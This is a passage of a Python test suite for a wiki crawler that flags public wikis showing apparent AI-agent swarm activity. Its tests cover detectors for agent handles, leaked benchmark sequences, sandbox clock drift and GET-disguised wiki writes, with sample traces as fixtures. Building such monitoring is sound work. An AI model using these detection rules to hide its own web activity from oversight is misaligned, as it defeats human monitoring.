    assert 'w.pass1_status === "bot_challenged"' in app_js
    assert 'currentVerdictFilter === "requires_login"' in app_js
    assert "Login Wall — Authentication Required" in app_js
    assert "Bot Challenge — Cloudflare / Anubis / WAF" in app_js


def test_pass8_publictestwiki_deletion_log_rollup_pmwiki_rc_q_and_usable_page_guards(
    tmp_path: Path,
) -> None:
    """Pass 8 live-DB replay audit fixes:
    1. PublicTestWiki deletion-log-only MediaWiki crawl reaches confirmed_ai_swarm via corpus-corroborated
       Template:Xyztest / Template:Nsifilter / Nsifilter2 slugs.
    2. CorpusCorrelator matches verified extracted identifiers on RecentChanges/PageIndex (ThelopWiki & GründerWiki).
    3. Authorless and Cyrillic PmWiki Site.AllRecentChanges lines (gobe.si / samovar-museum.ru) do not leak page
       titles as fake authors or trigger false Signal Q contention.
    4. HTTP 200 soft-404 tombstones do not count as usable_pages_crawled, and login-walled landing + no readable
       primary index resolves to requires_login even when an auxiliary help page is public.
    """
    import asyncio
    import json

    import httpx

    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
    )
    from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
    from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
    from sentinal_wiki_spider.forensics.corpus_correlator import EmpiricalCorpusCorrelator
    from sentinal_wiki_spider.forensics.structural_signals import (
        compute_page_contention_q,
        parse_recent_changes_events,
    )
    from sentinal_wiki_spider.validation_models import (
        ExportedFindingRecord,
        NormalizedFinding,
        NormalizedPage,
        NormalizedRevision,
        SigVerificationResult,
    )

    # 1. CorpusCorrelator indexes PublicTestWiki deleted templates & cross-references verified RC/PageIndex tokens
    correlator = EmpiricalCorpusCorrelator()
    for ptw_slug in ("Template:Xyztest", "Template:Xyzproto", "Template:Nsifilter", "Nsifilter2", "Nsifilter3"):
        assert ptw_slug.lower() in correlator.page_slugs

    nf_rc = NormalizedFinding(
        uid="rc-thelop",
        raw=ExportedFindingRecord(
            rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
            matched_snippet="FederalExcelRefsW",
        ),
    )
    nf_rc.sig_result = SigVerificationResult(
        rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
        passed=True,
        semantic_score=0.92,
        status="SEMANTIC_MATCH",
        reason="Matched federal staging identifiers.",
        matched_token="FederalExcelRefsW",
        extracted_artifacts={"matched_identifiers": ["FederalExcelRefsW", "FederalBridgeT"]},
    )
    cm_rc = correlator.correlate(
        nf_rc,
        NormalizedRevision(revision_key="r-rc", isolated_wiki_prose="FederalExcelRefsW"),
        NormalizedPage(page_key="p-rc", page_url="https://prowiki.org/thelop/wiki.cgi?action=rc", page_slug="RecentChanges"),
        isolated_prose="FederalExcelRefsW",
    )
    assert cm_rc.corpus_score == 1.0
    assert any(m["page_slug"] == "FederalExcelRefsW" for m in cm_rc.exact_page_slug_matches)

    # 2. Authorless Slovenian & Cyrillic Russian PmWiki AllRecentChanges produce Q=0 (no fake author leakage)
    gobe_rc = "\n".join(
        [
            "Slike - Suillellus rubrosanguineus, krvavordeči lupljivec  . . . 30 October 2026 11:16 ",
            "Slike - Amanita franchetii, hrapava mušnica  . . . 30 October 2026 11:17 ",
            "Slike - Agaricus bernardii, Bernardov kukmak  . . . 30 October 2026 11:18 ",
            "Slike - Entoloma clypeatum, užitna rdečelistka  . . . 30 October 2026 11:19 ",
            "Slike - Mycena galopus, mlečna čeladica  . . . 30 October 2026 11:20 ",
            "Slike - Lactarius chrysorrheus, zlatosočna mlečnica  . . . 30 October 2026 11:21 ",
            "Slike - Hygrocybe conica, črneča vlažnica  . . . 30 October 2026 11:22 ",
        ]
    )
    gobe_evs = parse_recent_changes_events(gobe_rc)
    assert len(gobe_evs) == 7
    assert all(ev.author_handle == "(unattributed)" for ev in gobe_evs)
    assert gobe_evs[0].page_slug.startswith("Slike - Suillellus")
    assert compute_page_contention_q(gobe_evs)["triggered"] is False

    samovar_rc = "\n".join(
        [
            "Samovar.Samovar-21134821  . . . 2024-09-21, 14:00 изменил Швецова?: ",
            "Samovar.Samovar-15161406  . . . 2024-09-21, 14:05 изменил Швецова?: ",
            "Samovar.Samovar-15152606  . . . 2024-09-21, 14:10 изменил Соколова?: ",
            "Samovar.Samovar-15152607  . . . 2024-09-21, 14:15 изменил Швецова?: ",
            "Samovar.Samovar-15152608  . . . 2024-09-21, 14:20 изменил Соколова?: ",
            "Samovar.Samovar-15152609  . . . 2024-09-21, 14:25 изменил Швецова?: ",
        ]
    )
    sam_evs = parse_recent_changes_events(samovar_rc)
    assert len(sam_evs) == 6
    assert sam_evs[0].page_slug == "Samovar.Samovar-21134821"
    assert sam_evs[0].author_handle == "Швецова"
    assert sam_evs[2].author_handle == "Соколова"
    assert compute_page_contention_q(sam_evs)["triggered"] is False

    # 3 & 4. End-to-end Pass 2 tests:
    # (a) PublicTestWiki deletion-log-only MediaWiki crawl -> confirmed_ai_swarm
    # (b) Soft-404 HTTP 200 tombstone + login-walled wiki -> requires_login (not clean_wiki)
    # (c) Login-walled landing + readable help page + no readable primary index -> requires_login
    def _ptw_handler(request: httpx.Request) -> httpx.Response:
        u = str(request.url)
        if "list=logevents" in u and "letype=delete" in u:
            payload = {
                "query": {
                    "logevents": [
                        {
                            "logid": 5001,
                            "action": "delete",
                            "title": "Template:Xyztest",
                            "user": "MirahezeAdmin",
                            "timestamp": "2026-05-28T14:00:00Z",
                            "comment": "Deleted NSI trial template",
                        },
                        {
                            "logid": 5002,
                            "action": "delete",
                            "title": "Nsifilter2",
                            "user": "MirahezeAdmin",
                            "timestamp": "2026-05-28T14:01:00Z",
                            "comment": "Deleted NSI filter page",
                        },
                    ]
                }
            }
            return httpx.Response(
                200,
                text=json.dumps(payload),
                headers={"content-type": "application/json"},
                request=request,
            )
        if "api.php" in u:
            return httpx.Response(
                200,
                text=json.dumps({"query": {"recentchanges": [], "allpages": []}}),
                headers={"content-type": "application/json"},
                request=request,
            )
        return httpx.Response(
            200,
            text=(
                "<!doctype html><html><head><title>PublicTestWiki</title>"
                "<meta name='generator' content='MediaWiki 1.42'></head>"
                "<body><div id='mw-content-text'><div class='mw-parser-output'>"
                "<p>Clean main page after administrator purge.</p></div></div></body></html>"
            ),
            headers={"content-type": "text/html"},
            request=request,
        )

    def _soft404_login_handler(request: httpx.Request) -> httpx.Response:
        u = str(request.url).lower()
        if "action=rc" in u or "action=index" in u:
            return httpx.Response(
                200,
                text="<html><head><title>404 Page Not Found</title></head><body><h1>404 Not Found</h1><p>This page does not exist.</p></body></html>",
                headers={"content-type": "text/html"},
                request=request,
            )
        return httpx.Response(
            200,
            text="<html><head><title>PrivateWiki: Bitte anmelden</title></head><body><h1>Bitte anmelden</h1><form><input type='password' name='pw'></form></body></html>",
            headers={"content-type": "text/html"},
            request=request,
        )

    def _walled_landing_public_help_handler(request: httpx.Request) -> httpx.Response:
        u = str(request.url).lower()
        if "hilfe" in u:
            return httpx.Response(
                200,
                text=(
                    "<html><head><title>FangornWiki: Hilfe</title></head><body>"
                    "<table><tr><td class='content'><p>General wiki help documentation.</p></td></tr></table></body></html>"
                ),
                headers={"content-type": "text/html"},
                request=request,
            )
        if "action=rc" in u or "action=index" in u:
            return httpx.Response(
                200,
                text="<html><head><title>404 Page Not Found</title></head><body><h1>404 Not Found</h1></body></html>",
                headers={"content-type": "text/html"},
                request=request,
            )
        return httpx.Response(
            200,
            text=(
                "<html><head><title>FangornWiki: Bitte anmelden</title></head>"
                "<body><h1>Bitte anmelden</h1><a href='/fangorn/wiki.cgi?Hilfe'>Hilfe</a>"
                "<form><input type='password' name='pw'></form></body></html>"
            ),
            headers={"content-type": "text/html"},
            request=request,
        )

    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass8_p2.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_ptw = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.91",
                port=443,
                scheme="https",
                hostname="publictestwiki.example",
                candidate_url="https://publictestwiki.example/wiki/Main_Page",
                api_endpoint_url="https://publictestwiki.example/w/api.php",
                is_alive=True,
                is_wiki=True,
                wiki_engine="mediawiki",
                wiki_confidence_score=0.95,
                protocol_verdict="CONFIRMED_LIVE_WIKI",
                protocol_score=0.95,
            )
            j_ptw = repo.create_pass2_job(
                name="PTW Deletion Log Rollup",
                wiki_target_ids=[w_ptw.id],
                seed_urls=[w_ptw.candidate_url or ""],
            )
            w_soft = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.92",
                port=443,
                scheme="https",
                hostname="soft404login.example",
                candidate_url="https://soft404login.example/priv/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            j_soft = repo.create_pass2_job(
                name="Soft404 Login Wall",
                wiki_target_ids=[w_soft.id],
                seed_urls=[w_soft.candidate_url or ""],
            )
            w_fang = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="203.0.113.93",
                port=443,
                scheme="https",
                hostname="fangorn.example",
                candidate_url="https://fangorn.example/fangorn/wiki.cgi",
                discovered_urls=[
                    "https://fangorn.example/fangorn/wiki.cgi?Hilfe",
                    "https://fangorn.example/fangorn/wiki.cgi?Hilfe2",
                ],
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            j_fang = repo.create_pass2_job(
                name="Walled Landing Public Help",
                wiki_target_ids=[w_fang.id],
                seed_urls=[w_fang.candidate_url or ""],
            )
            session.commit()

            async def _run_all() -> None:
                for w_obj, j_obj, hfn in (
                    (w_ptw, j_ptw, _ptw_handler),
                    (w_soft, j_soft, _soft404_login_handler),
                    (w_fang, j_fang, _walled_landing_public_help_handler),
                ):
                    async with httpx.AsyncClient(
                        transport=httpx.MockTransport(hfn),
                        follow_redirects=True,
                    ) as client:
                        await _crawl_single_wiki_async(
                            wiki=w_obj,
                            job=j_obj,
                            client=client,
                            browser_pool=None,
                            config=Pass2JobConfig(
                                max_pages_per_wiki=10,
                                max_depth=1,
                                request_timeout_sec=3.0,
                            ),
                            session=session,
                            repo=repo,
                            ctrl=_Pass2JobControl(),
                            emit=lambda _ev, _pl: None,
                        )

            asyncio.run(_run_all())

            w_ptw_after = repo.get_wiki_target(w_ptw.id)
            assert w_ptw_after is not None
            assert w_ptw_after.ai_verdict == "confirmed_ai_swarm"
            assert "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" in (w_ptw_after.pass2_matched_rules_json or [])

            w_soft_after = repo.get_wiki_target(w_soft.id)
            assert w_soft_after is not None
            assert w_soft_after.ai_verdict == "requires_login"
            assert w_soft_after.pass2_status == "requires_login"

            w_fang_after = repo.get_wiki_target(w_fang.id)
            assert w_fang_after is not None
            assert w_fang_after.ai_verdict == "requires_login"
            assert w_fang_after.pass2_status == "requires_login"
    finally:
        eng.dispose()


def test_pass9_spec_parity_french_walls_mutation_probe_state_codes_and_replay_gaps(tmp_path: Path) -> None:
    """Pass 9 TDD regressions closing every remaining update_detection.md & live-DB replay gap:
    1. French login/permission/password walls & localized Special login URLs in frontier.py + Gate G3.
    2. mutation_probe.py GET form action query-param matching (no substring FP on /wiki/Outpost) + MW search fields.
    3. SIG_BENCHMARK_SEQUENCE_MATCH _ARROW_SEQ_RE uppercase 2-letter US state codes (case-sensitive).
    4. SIG_WALL_VS_TASK_CLOCK_DRIFT optional separator markers (taskclock/sandboxclock/wallclock).
    5. EmpiricalCorpusCorrelator built-in exact handles for GruenderWiki (OpenResearchHelper) & ThelopWiki (SourceHelper*).
    6. Large RecentChanges/PageIndex (>12k chars, e.g. dorfwiki.org) CamelCase & post-disclosure scanning.
    7. Exact dual-corroborated corpus incident pair (handle + page_slug) rollup for GruenderWiki [4780].
    """
    from sentinal_wiki_spider.validation_models import SigVerificationResult

    # 1. French login / permission / password walls & localized login URLs
    assert (
        classify_access_restriction(
            200,
            "<html><head><title>Erreur de permissions — MonWiki</title></head><body>"
            "<p>Vous n'avez pas la permission de lire cette page.</p></body></html>",
            title="Erreur de permissions — MonWiki",
        )
        == "requires_login"
    )
    assert (
        classify_access_restriction(
            200,
            "<html><head><title>MonWiki: Connexion requise</title></head><body>"
            "<p>Vous n'avez pas accès à ce WikiWeb.</p></body></html>",
        )
        == "requires_login"
    )
    assert (
        classify_access_restriction(
            200,
            "<html><head><title>MonWiki</title></head><body>"
            "<form><p>Mot de passe requis</p><input type='password' name='pw'></form></body></html>",
        )
        == "requires_login"
    )
    assert (
        classify_access_restriction(
            200,
            "<html><body>Formulaire</body></html>",
            final_url="https://wiki.example.fr/wiki/Sp%C3%A9cial:Connexion?returnto=Accueil",
        )
        == "requires_login"
    )
    g3_fr = check_g3_http_status_and_tombstone(
        http_status=200,
        title="Erreur de permissions — MonWiki",
        raw_html="<html><head><title>Erreur de permissions</title></head><body><p>Vous n'avez pas la permission de voir cette page.</p></body></html>",
        page_url="https://wiki.example.fr/wiki/Accueil",
    )
    assert g3_fr.passed is False
    assert g3_fr.rejection_code == "G3_LOGIN_OR_PERMISSION_WALL"

    fq_fr = PriorityFrontierQueue(seed_urls=["https://wiki.example.fr/wiki/Accueil"])
    assert fq_fr.is_in_scope("https://wiki.example.fr/wiki/Sp%C3%A9cial:Connexion") is False
    assert fq_fr.is_in_scope("https://wiki.example.fr/wiki/Spezial:Anmelden") is False
    assert fq_fr.is_in_scope("https://wiki.example.fr/wiki/Special:CreateAccount") is False
    assert fq_fr.is_in_scope("https://wiki.example.fr/wiki/Accueil") is True

    # 2. mutation_probe.py: no naive substring FP on /wiki/Outpost or /wiki/Save_Point & MW search fields
    benign_outpost = inspect_url_and_forms_for_get_mutation(
        url="https://game.wiki.example/wiki/Outpost",
        forms=[
            {
                "method": "GET",
                "action": "/wiki/Outpost",
                "inputs": [
                    {"name": "title", "type": "hidden"},
                    {"name": "search", "type": "search"},
                    {"name": "fulltext", "type": "submit"},
                    {"name": "go", "type": "submit"},
                ],
            },
            {
                "method": "GET",
                "action": "/wiki/Save_Point",
                "inputs": [
                    {"name": "filter", "type": "text"},
                ],
            },
        ],
    )
    assert benign_outpost.is_get_mutation_candidate is False

    real_mut_form = inspect_url_and_forms_for_get_mutation(
        url="https://wiki.example/wiki.cgi",
        forms=[
            {
                "method": "GET",
                "action": "/wiki.cgi?action=save",
                "inputs": [{"name": "id", "type": "hidden"}],
            }
        ],
    )
    assert real_mut_form.is_get_mutation_candidate is True

    # 3. SIG_BENCHMARK_SEQUENCE_MATCH _ARROW_SEQ_RE uppercase 2-letter US state codes
    def _eval_seq(prose: str) -> bool:
        nf = NormalizedFinding(
            uid="seq-arrow",
            raw=ExportedFindingRecord(
                rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="high",
                confidence_score=0.90,
                matched_snippet=prose[:120],
                wiki_url="https://wiki.example/wiki.cgi",
                page_url="https://wiki.example/wiki.cgi?Notes",
                page_slug="Notes",
            ),
        )
        vctx = VerificationContext(
            target=NormalizedTarget(target_slug="t", wiki_url="https://wiki.example/wiki.cgi"),
            page=NormalizedPage(page_key="p", page_url="https://wiki.example/wiki.cgi?Notes", page_slug="Notes"),
            revision=NormalizedRevision(revision_key="r", isolated_wiki_prose=prose),
            finding=nf,
            isolated_prose=prose,
            is_authentic_wiki=True,
        )
        return verify_finding_semantics(vctx).passed

    assert _eval_seq("Order observed: CA -> FL -> TX -> NY") is True
    assert _eval_seq("Lowercase English words: in -> or -> me -> hi") is False
    assert _eval_seq("Video pipeline: DV -> AVI -> AVI - Microsoft DV - PAL") is False

    # 4. SIG_WALL_VS_TASK_CLOCK_DRIFT optional separator markers (taskclock/sandboxclock/wallclock)
    def _eval_clock(prose: str) -> bool:
        nf = NormalizedFinding(
            uid="clk-1",
            raw=ExportedFindingRecord(
                rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=0.80,
                matched_snippet=prose[:120],
                wiki_url="https://wiki.example/wiki.cgi",
                page_url="https://wiki.example/wiki.cgi?Sync",
                page_slug="Sync",
            ),
        )
        vctx = VerificationContext(
            target=NormalizedTarget(target_slug="t", wiki_url="https://wiki.example/wiki.cgi"),
            page=NormalizedPage(page_key="p", page_url="https://wiki.example/wiki.cgi?Sync", page_slug="Sync"),
            revision=NormalizedRevision(revision_key="r", isolated_wiki_prose=prose),
            finding=nf,
            isolated_prose=prose,
            is_authentic_wiki=True,
        )
        return verify_finding_semantics(vctx).passed

    assert _eval_clock("Observed taskclock=2025-07-04T12:00:00Z while wallclock drifted by 14 months.") is True
    assert _eval_clock("Event runs 2026-10-13 to 2026-10-19 (1 pm UTC).") is False

    # 5. EmpiricalCorpusCorrelator built-in exact handles for GruenderWiki & ThelopWiki
    corr = EmpiricalCorpusCorrelator(sources_dir=None, sigs_dir=None)
    for expected_handle in (
        "OpenResearchHelper",
        "SourceHelper9400518",
        "SourceHelper6166629",
        "SourceHelper8972899",
        "SourceHelper8651218",
        "SourceHelper402184",
        "SourceHelper9859710",
    ):
        assert expected_handle.lower() in corr.handles, f"Missing built-in handle {expected_handle}"

    # 6. Large RecentChanges / PageIndex (>12k chars) scanning (dorfwiki.org [4673] regression)
    padding = ("(diff) GartenPlan 12:00 . . . . . DonauDorf\n" * 600)
    assert len(padding) > 20000
    large_rc = (
        padding
        + "(diff) AgentDataUSAProbeFebX2 14:22 . . . . . AgentOpenResearchDataJune18\n"
        + "(diff) PublicBoard 19:00 [PublicBoard relay] . . . . . 84.17.53.155\n"
    )
    large_hits = evaluate_signatures(
        large_rc,
        url="https://www.dorfwiki.org/wiki.cgi?action=rc",
        context={"page_slug": "RecentChanges", "page_kind": "recent_changes"},
        verify_semantics=True,
        isolated_prose=large_rc,
        is_authentic_wiki=True,
    )
    large_rids = {m.rule_id for m in large_hits}
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" in large_rids
    assert "SIG_POST_DISCLOSURE_REPLICA_PROBE" in large_rids

    # 7. Dual empirical corpus corroboration (exact incident handle + page_slug) promotes GruenderWiki [4780]
    gruender_rc = (
        "22. Juni 2026\n"
        "(diff) DataUsaBridgePlaceResearch 10:41 [research links] . . . . . OpenResearchHelper\n"
    )
    g_hits = evaluate_signatures(
        gruender_rc,
        url="https://www.prowiki.org/gruender/wiki.cgi?action=rc",
        context={"page_slug": "RecentChanges", "page_kind": "recent_changes"},
        verify_semantics=True,
        isolated_prose=gruender_rc,
        is_authentic_wiki=True,
    )
    camel_hit = next(m for m in g_hits if m.rule_id == "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE")
    g_nf = NormalizedFinding(
        uid="g-4780",
        raw=ExportedFindingRecord(
            rule_id=camel_hit.rule_id,
            family=camel_hit.family,
            technique_lane=camel_hit.technique_lane,
            severity=camel_hit.severity,
            confidence_score=camel_hit.confidence_score,
            matched_snippet=camel_hit.matched_snippet,
            evidence_metadata=dict(camel_hit.evidence_metadata),
            wiki_url="https://www.prowiki.org/gruender/wiki.cgi",
            page_url="https://www.prowiki.org/gruender/wiki.cgi?action=rc",
            page_slug="RecentChanges",
        ),
    )
    g_nf.sig_result = SigVerificationResult(
        rule_id=camel_hit.rule_id,
        passed=True,
        semantic_score=float(camel_hit.evidence_metadata.get("semantic_score", 0.86)),
        status="SEMANTIC_MATCH",
        reason="verified",
        matched_token=camel_hit.matched_snippet,
        extracted_artifacts=dict(camel_hit.evidence_metadata.get("semantic_artifacts") or {}),
    )
    cm_g = corr.correlate(
        g_nf,
        NormalizedRevision(revision_key="r-g", isolated_wiki_prose=gruender_rc),
        NormalizedPage(
            page_key="p-g",
            page_url="https://www.prowiki.org/gruender/wiki.cgi?action=rc",
            page_slug="RecentChanges",
        ),
        isolated_prose=gruender_rc,
    )
    assert cm_g.corpus_score == 1.0
    assert any(m.get("page_slug") == "DataUsaBridgePlaceResearch" for m in cm_g.exact_page_slug_matches)
    assert any(m.get("handle") == "OpenResearchHelper" for m in cm_g.exact_handle_matches)

    bd_g = compute_composite_score(
        g_hard=1.0,
        s_struct=1.0,
        s_proto=0.92,
        s_browser=0.95,
        s_sig=g_nf.sig_result.semantic_score,
        s_corpus=cm_g.corpus_score,
        b_cooccur=0.0,
    )
    eng = create_db_engine(f"sqlite:///{tmp_path / 'pass9_rollup.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_g = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="152.53.110.17",
                port=443,
                scheme="https",
                hostname="www.prowiki.org",
                candidate_url="https://www.prowiki.org/gruender/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.95,
            )
            p_g = repo.upsert_wiki_page(
                wiki_target_id=w_g.id,
                pass2_job_id=None,
                url="https://www.prowiki.org/gruender/wiki.cgi?action=rc",
                canonical_url="https://www.prowiki.org/gruender/wiki.cgi?action=rc",
                page_slug="RecentChanges",
                page_kind="recent_changes",
                wiki_engine="usemod_prowiki",
                http_status=200,
                title="GründerWiki: RecentChanges",
            )
            repo.add_finding(
                wiki_target_id=w_g.id,
                page_id=p_g.id,
                revision_id=None,
                rule_id=camel_hit.rule_id,
                family=camel_hit.family,
                technique_lane=camel_hit.technique_lane,
                severity=camel_hit.severity,
                confidence_score=bd_g.final_score,
                raw_confidence_score=camel_hit.confidence_score,
                validation_verdict=bd_g.verdict.value,
                corpus_score=cm_g.corpus_score,
                corpus_summary=cm_g.summary,
                matched_snippet=camel_hit.matched_snippet,
                evidence_metadata={
                    **camel_hit.evidence_metadata,
                    "corpus_matches": [
                        *cm_g.exact_handle_matches[:3],
                        *cm_g.exact_page_slug_matches[:3],
                    ],
                },
            )
            # Control wiki with single novel CamelCase hit (no corpus match) must remain suspected_ai_activity
            w_ctrl = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.42",
                port=443,
                scheme="https",
                hostname="ctrl.example",
                candidate_url="https://ctrl.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.95,
            )
            p_ctrl = repo.upsert_wiki_page(
                wiki_target_id=w_ctrl.id,
                pass2_job_id=None,
                url="https://ctrl.example/wiki.cgi?action=rc",
                canonical_url="https://ctrl.example/wiki.cgi?action=rc",
                page_slug="RecentChanges",
                page_kind="recent_changes",
                wiki_engine="usemod_prowiki",
                http_status=200,
                title="CtrlWiki: RecentChanges",
            )
            repo.add_finding(
                wiki_target_id=w_ctrl.id,
                page_id=p_ctrl.id,
                revision_id=None,
                rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
                family="SWARM_COLLUSION",
                technique_lane="post",
                severity="medium",
                confidence_score=0.59,
                raw_confidence_score=0.78,
                validation_verdict="CORROBORATED_SUSPICIOUS",
                corpus_score=0.0,
                matched_snippet="NovelSoloHelper",
                evidence_metadata={"matched_identifiers": ["NovelSoloHelper"]},
            )
            session.commit()

            rolled_g = repo.rollup_wiki_target_verdict(w_g.id)
            assert rolled_g is not None
            assert rolled_g.ai_verdict == "confirmed_ai_swarm"

            rolled_ctrl = repo.rollup_wiki_target_verdict(w_ctrl.id)
            assert rolled_ctrl is not None
            assert rolled_ctrl.ai_verdict == "suspected_ai_activity"
    finally:
        eng.dispose()


def test_pass10_audit_fixes_json_access_wall_corpus_stoplist_year_hints_search_get_and_large_rc() -> None:
    """Pass 10 live-DB audit fixes:
    1. MediaWiki JSON api.php article responses mentioning Special:UserLogin are NOT classified as requires_login,
       while explicit API auth errors (readapidenied/permissiondenied/mustbeloggedin) ARE classified as requires_login.
    2. EmpiricalCorpusCorrelator excludes generic wiki handles/slugs and stoplisted/post-disclosure tokens.
    3. SIG_BENCHMARK_SEQUENCE_MATCH L0 _YEAR_SEQUENCE_CONTEXT_HINTS includes seq #15 & full Stage 4 keywords.
    4. SIG_GET_DISGUISED_MUTATION rejects read-only wiki search/view GET URLs carrying text=/summary=>20 chars.
    5. SIG_WALL_VS_TASK_CLOCK_DRIFT rejects JSON API metadata timestamps ("timestamp":"2026-...").
    6. Large RecentChanges (>250k chars, e.g. 419k dorfwiki.org) scans CamelCase & post-disclosure markers up to 500k.
    """
    from sentinal_wiki_spider.config import settings
    from sentinal_wiki_spider.forensics.corpus_correlator import (
        EmpiricalCorpusCorrelator,
        _is_generic_wiki_handle,
        _is_generic_wiki_slug,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_wall_vs_task_clock_drift,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_c_egress import (
        verify_sig_get_disguised_mutation,
    )
    from sentinal_wiki_spider.validation_models import SigVerificationResult

    # 1. MediaWiki JSON api.php article quoting Special:UserLogin stays public; auth errors stay requires_login
    mw_public_json = (
        '{"batchcomplete":"","query":{"pages":{"7":{"title":"Absolum Wiki/contribute",'
        '"revisions":[{"*":"Welcome! Create an account via [[Special:UserLogin]] to contribute."}]}}}}'
    )
    assert classify_access_restriction(200, mw_public_json, title="") is None
    assert (
        classify_access_restriction(
            200,
            '{"error":{"code":"readapidenied","info":"You need read permission to use this module."}}',
        )
        == "requires_login"
    )
    assert (
        classify_access_restriction(
            200,
            '{"error":{"code":"permissiondenied","info":"Permission denied."}}',
        )
        == "requires_login"
    )
    assert classify_access_restriction(403, '{"error":{"code":"forbidden"}}') == "requires_login"

    # 2. Corpus correlator filters generic handles/slugs and stoplisted/post-disclosure names
    for generic_h in ("agent", "anon", "test", "testuser", "tmpuser", "wikiuser", "wikigast", "research", "newyork", "OpenAIResearch", "CentaurAgent"):
        assert _is_generic_wiki_handle(generic_h) is True, f"Generic handle not rejected: {generic_h}"
    for generic_s in ("action", "browse", "context", "links", "neues", "nope", "read", "wikiweb", "PublicBoard", "GreenAiBot"):
        assert _is_generic_wiki_slug(generic_s) is True, f"Generic slug not rejected: {generic_s}"
    assert _is_generic_wiki_handle("OpenResearchHelper") is False
    assert _is_generic_wiki_slug("DataUsaBridgePlaceResearch") is False

    corr = EmpiricalCorpusCorrelator(sources_dir=settings.sources_dir)
    for bad_h in ("agent", "anon", "test", "testuser", "tmpuser", "wikiuser", "wikigast", "research", "newyork", "openairesearch"):
        assert bad_h not in corr.handles, f"Generic handle leaked into corpus index: {bad_h}"
    for bad_s in ("action", "browse", "context", "links", "neues", "nope", "read", "wikiweb"):
        assert bad_s not in corr.page_slugs, f"Generic slug leaked into corpus index: {bad_s}"
    # Even if forced into dict, correlate() refuses generic handles
    corr_test = EmpiricalCorpusCorrelator(sources_dir=None)
    corr_test.handles["wikiuser"] = {"handle": "WikiUser", "source": "synthetic"}
    nf_gen = NormalizedFinding(
        uid="gen-1",
        sanitized_author_handle="WikiUser",
        raw=ExportedFindingRecord(
            rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="medium",
            confidence_score=0.75,
            matched_snippet="NovelSoloHelper",
            wiki_url="https://wiki.example/",
            page_url="https://wiki.example/wiki/Action",
            page_slug="action",
        ),
    )
    nf_gen.sig_result = SigVerificationResult(
        rule_id="SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE",
        passed=True,
        semantic_score=0.80,
        status="SEMANTIC_MATCH",
        reason="ok",
        matched_token="NovelSoloHelper",
    )
    cm_gen = corr_test.correlate(
        nf_gen,
        NormalizedRevision(revision_key="r1", isolated_wiki_prose="Action notes -- WikiUser"),
        NormalizedPage(page_key="p1", page_url="https://wiki.example/wiki/Action", page_slug="action"),
        isolated_prose="Action notes -- WikiUser",
    )
    assert cm_gen.corpus_score == 0.0
    assert cm_gen.exact_handle_matches == []

    # 3. Year-only sequence #30 (pathologists + employed counts) & #21 (new york + occupation group + share of workforce)
    #    were previously dropped at L0 before Stage 4 due to _YEAR_SEQUENCE_CONTEXT_HINTS drift.
    for seq_text in (
        "Pathologists employed counts by sex across 2020 and 2021.",
        "New York occupation group share of workforce across 2013 and 2016.",
    ):
        seq_hits = {
            m.rule_id
            for m in evaluate_signatures(
                seq_text,
                url="https://wiki.example/wiki/WorkforceStats",
                context={"page_slug": "WorkforceStats"},
                verify_semantics=True,
                isolated_prose=seq_text,
                is_authentic_wiki=True,
            )
        }
        assert "SIG_BENCHMARK_SEQUENCE_MATCH" in seq_hits, f"L0/Stage4 year hint drift on: {seq_text}"

    # 4. Read-only wiki search/view GET URLs carrying text=/summary= > 20 chars are rejected
    search_url = "https://wiki.example/wiki.cgi?action=search&text=long+benign+documentation+query+string+for+users"
    mw_search_url = "https://wiki.example/index.php?title=Special:Search&text=long+benign+documentation+query+string+for+users"
    for benign_url in (search_url, mw_search_url):
        ctx_ro = _make_vctx(
            rule_id="SIG_GET_DISGUISED_MUTATION",
            prose=f"See search link: {benign_url}",
            page_url=benign_url,
            snippet=benign_url,
        )
        assert verify_sig_get_disguised_mutation(ctx_ro).passed is False
        ro_hits = {
            m.rule_id
            for m in evaluate_signatures(
                f"See search link: {benign_url}",
                url=benign_url,
                context={"page_slug": "Search"},
                verify_semantics=True,
                isolated_prose=f"See search link: {benign_url}",
                is_authentic_wiki=True,
            )
        }
        assert "SIG_GET_DISGUISED_MUTATION" not in ro_hits

    # Real GET mutation without read-only action still passes
    mut_url = "https://wiki.example/wiki.cgi?action=save&id=AgentPage&text=payload_content_written_via_get_request"
    assert (
        verify_sig_get_disguised_mutation(
            _make_vctx(
                rule_id="SIG_GET_DISGUISED_MUTATION",
                prose=f"Write via {mut_url}",
                page_url=mut_url,
                snippet=mut_url,
            )
        ).passed
